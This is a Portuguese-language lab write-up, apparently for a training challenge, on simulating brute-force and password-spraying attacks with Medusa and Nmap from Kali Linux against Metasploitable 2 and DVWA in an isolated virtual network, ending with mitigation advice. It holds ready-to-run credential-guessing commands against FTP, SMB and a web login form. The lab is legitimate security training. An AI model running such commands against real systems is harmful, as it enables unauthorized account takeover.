# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para o desafio da DIO com o objetivo de configurar um ambiente controlado de laboratório, simular ataques de força bruta e *password spraying* utilizando a ferramenta **Medusa** no **Kali Linux**, e documentar medidas de prevenção e mitigação.

**Aviso Legal e Ético:** Todos os testes e exemplos deste repositório foram realizados exclusivamente em um ambiente virtual isolado e autorizado (VirtualBox — Rede Interna / Host-Only). Nunca execute testes de intrusão ou força bruta contra sistemas sem autorização explícita.

## Objetivos
- Configurar duas máquinas virtuais em rede isolada no VirtualBox (**Kali Linux** e **Metasploitable 2**).
- Validar conectividade e descobrir serviços ativos com **Nmap**.
- Executar testes controlados de autenticação utilizando **Medusa** em serviços como **FTP**, **SMB** e **Web (DVWA)**.
- Propor medidas práticas de mitigação e *hardening*.

## Ambiente de Laboratório

- **Virtualizador:** Oracle VirtualBox
- **Rede:** Rede isolada sem exposição externa (`Host-Only` / `Rede Interna`)
- **Máquina Atacante:** Kali Linux (`192.168.56.4`)
- **Máquina Alvo:** Metasploitable 2 (`192.168.56.10`)

### Configuração e validação de conectividade

**No Kali Linux:**
```bash
ip addr show eth0
ping -c 3 192.168.56.10
```

## Evidências de Execução

- **Conectividade com o alvo:**
  ![Teste de conectividade com ping](images/01-ping-metasploitable.png)

- **Enumeração de portas e versões:**
  ![Scan Nmap no Metasploitable 2](images/02-nmap-scan.png)

## Wordlists Utilizadas

- `wordlists/users.txt`: lista de usuários para testes controlados de autenticação.
- `wordlists/passwords.txt`: lista de senhas comuns/fracas para validação em laboratório.

- **Lista de usuários:**
  ![Wordlist de usuários](images/01-wordlist-users.png)

- **Lista de senhas:**
  ![Wordlist de senhas](images/02-wordlist-password.png)

## Reconhecimento e Enumeração (Nmap)

```bash
nmap -sV -p21,22,80,139,445 192.168.56.10
```

Serviços identificados no alvo:
- **21/tcp** — FTP (`vsftpd 2.3.4`)
- **22/tcp** — SSH (`OpenSSH 4.7p1`)
- **80/tcp** — HTTP (`Apache httpd 2.2.8` / DVWA)
- **139/tcp e 445/tcp** — SMB / NetBIOS (`Samba smbd 3.X - 4.X`)

## Testes com Medusa

### 1. Força Bruta em FTP (Porta 21)
```bash
medusa -h 192.168.56.10 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp
```

### 2. Password Spraying em SMB (Porta 445)
```bash
medusa -h 192.168.56.10 -U wordlists/users.txt -p msfadmin -M smbnt
```

### 3. Automação em Formulário Web (DVWA)
```bash
medusa -h 192.168.56.10 -U wordlists/users.txt -P wordlists/passwords.txt -M web-form -m FORM:"dvwa/login.php" -m DENY-SIGNAL:"Login failed"
```

## Medidas de Mitigação e Prevenção

- **Política de senhas fortes:** exigir senhas longas, únicas e alterar credenciais padrão.
- **Bloqueio de conta e *rate limiting*:** limitar tentativas consecutivas e aplicar bloqueios temporários.
- **Autenticação Multifator (MFA):** reduzir o impacto de credenciais comprometidas.
- **Monitoramento e bloqueio automático:** usar **Fail2Ban**, WAF e SIEM (como **Wazuh**) para detectar e bloquear picos de falhas.
- **Redução de superfície de ataque:** desativar serviços legados sem criptografia e restringir o acesso por firewall ou VPN.

## Estrutura do Repositório

- `README.md`: documentação completa do laboratório.
- `images/`: capturas de tela com evidências dos testes.
- `wordlists/`: listas de usuários (`users.txt`) e senhas (`passwords.txt`).

## Referências
- [Kali Linux](https://www.kali.org/)
- [Medusa](https://github.com/jmk-foofus/medusa)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [DVWA](https://github.com/digininja/DVWA)
